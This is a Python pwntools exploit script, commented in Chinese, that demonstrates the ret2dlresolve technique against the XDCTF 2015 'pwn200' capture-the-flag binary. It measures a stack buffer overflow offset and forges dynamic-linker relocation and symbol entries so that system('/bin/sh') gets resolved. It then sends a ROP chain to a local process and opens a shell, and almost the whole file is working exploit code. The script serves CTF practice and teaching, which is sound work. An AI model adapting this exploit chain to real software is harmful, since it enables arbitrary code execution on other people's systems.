#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2dlresolve
======================================
目标: ./pwn200   (2015-XDCTF-pwn200 的 32 位 partial RELRO 版本)

----
    python3 ret2dlresolve_exp.py
    python3 ret2dlresolve_exp.py --cmd "id"
"""
import argparse
import sys

from pwn import (ELF, ROP, Ret2dlresolvePayload, context, flat, p32,
                 process, u32)

from exp_common import finish, measure_offset, show_checksec, step

context.log_level = "warn"
context.arch = "i386"

BIN = "./pwn200"
EXPECT_OFFSET = 112               # vuln: buf 在 ebp-0x6c, 返回地址在 ebp+4
FIRST_READ = 256                  # vuln 里 read(0, buf, 256)


def hexdump(data: bytes, base: int, title: str):
    print(f"{title} ({len(data)} 字节, 起始 {base:#x}):")
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        hexs = " ".join(f"{b:02x}" for b in chunk)
        text = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        print(f"  {base + i:#08x}: {hexs:<47} {text}")


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2dlresolve exp")
    parser.add_argument("--cmd", help="拿到 shell 后自动执行的命令 (省略则进入交互)")
    args = parser.parse_args()

    elf = ELF(BIN, checksec=False)
    context.binary = elf

    step(1, "检查保护机制")
    show_checksec(elf)
    print("-> Partial RELRO: 仍保留延迟绑定, 第一次调用 libc 函数时才解析")
    print("-> NX: 不能执行栈上代码; 无 PIE: 地址固定; 无 canary: 可覆盖返回地址")

    step(2, "定位漏洞并实测偏移")
    print("vuln() 里 read(0, buf, 256) 没有长度限制:")
    print("  0x08048528  lea  eax, [ebp-0x6c]   ; buf")
    print("  0x0804852e  call read@plt           ; 漏洞点")
    off = measure_offset(BIN, func="read", where="vuln") or EXPECT_OFFSET
    if off != EXPECT_OFFSET:
        print(f"! 实测偏移 {off} 与预期 {EXPECT_OFFSET} 不一致")
        return 2

    step(3, "原理与要素: 让链接器自己解析 system")
    plt0 = elf.get_section_by_name(".plt").header.sh_addr
    rel_plt = elf.get_section_by_name(".rel.plt").header.sh_addr
    dynsym = elf.get_section_by_name(".dynsym").header.sh_addr
    dynstr = elf.get_section_by_name(".dynstr").header.sh_addr
    print(f"PLT0     = {plt0:#x}   (push link_map; jmp _dl_runtime_resolve)")
    print(f".rel.plt = {rel_plt:#x}   (重定位表)")
    print(f".dynsym  = {dynsym:#x}   (符号表, 每项 16 字节)")
    print(f".dynstr  = {dynstr:#x}   (字符串表)")
    print("程序里没有 system, 但链接器会按名字解析 —— 名字和表项都可以伪造")
    print("攻击链: 第一次 read 填 ROP 链 -> 第二次 read 把伪造结构写进 bss")
    print("         -> 跳 PLT0, 带一个指向伪造表项的 reloc_offset")

    step(4, "构造伪造结构 (pwntools 生成, 这里把它拆开验证)")
    dl = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
    print(f"data_addr   = {dl.data_addr:#x}   (选在 .bss 之后的可写页)")
    print(f"reloc_offset= {dl.reloc_index:#x}   (相对 .rel.plt 的字节偏移)")

    rel_addr = dl.jmprel + dl.reloc_index
    r_offset = u32(dl.payload[rel_addr - dl.data_addr:][:4])
    r_info = u32(dl.payload[rel_addr - dl.data_addr + 4:][:4])
    sym_index = r_info >> 8
    sym_addr = dl.symtab + 16 * sym_index
    st_name = u32(dl.payload[sym_addr - dl.data_addr:][:4])
    str_addr = dl.strtab + st_name
    print(f"假重定位项 Elf32_Rel @ {rel_addr:#x}:")
    print(f"    r_offset = {r_offset:#x}   (解析结果写回这里, 即 data_addr)")
    print(f"    r_info   = {r_info:#x}   (符号下标 {sym_index:#x}, 类型 {r_info & 0xff:#x})")
    print(f"假符号项 Elf32_Sym @ {sym_addr:#x}:")
    print(f"    st_name  = {st_name:#x}   -> 指向 {str_addr:#x}")
    print(f"    {str_addr:#x} 处的内容: {dl.payload[str_addr - dl.data_addr:][:16]!r}")
    hexdump(dl.payload, dl.data_addr, "伪造结构原始字节")

    step(5, "构造 ROP 链")
    rop = ROP(elf)
    rop.read(0, dl.data_addr, len(dl.payload))   # 第二次 read: 写伪造结构
    rop.ret2dlresolve(dl)                        # 跳 PLT0 触发解析
    chain = rop.chain()
    print(rop.dump())
    print(f"第一段: 栈上 ROP 链 {len(chain)} 字节, 从偏移 {off} 开始")
    print(f"第二段: 伪造结构 {len(dl.payload)} 字节, 从偏移 {FIRST_READ} 开始")
    print(f"第一次 read 读 {FIRST_READ} 字节 (恰好是溢出点), 第二次 read 读结构")

    step(6, "发送并验证")
    payload = flat({off: chain, FIRST_READ: dl.payload})
    p = process(BIN)
    p.recvuntil(b"Welcome to XDCTF2015~!\n")
    p.sendline(payload)
    return finish(p, args.cmd)


if __name__ == "__main__":
    sys.exit(main())
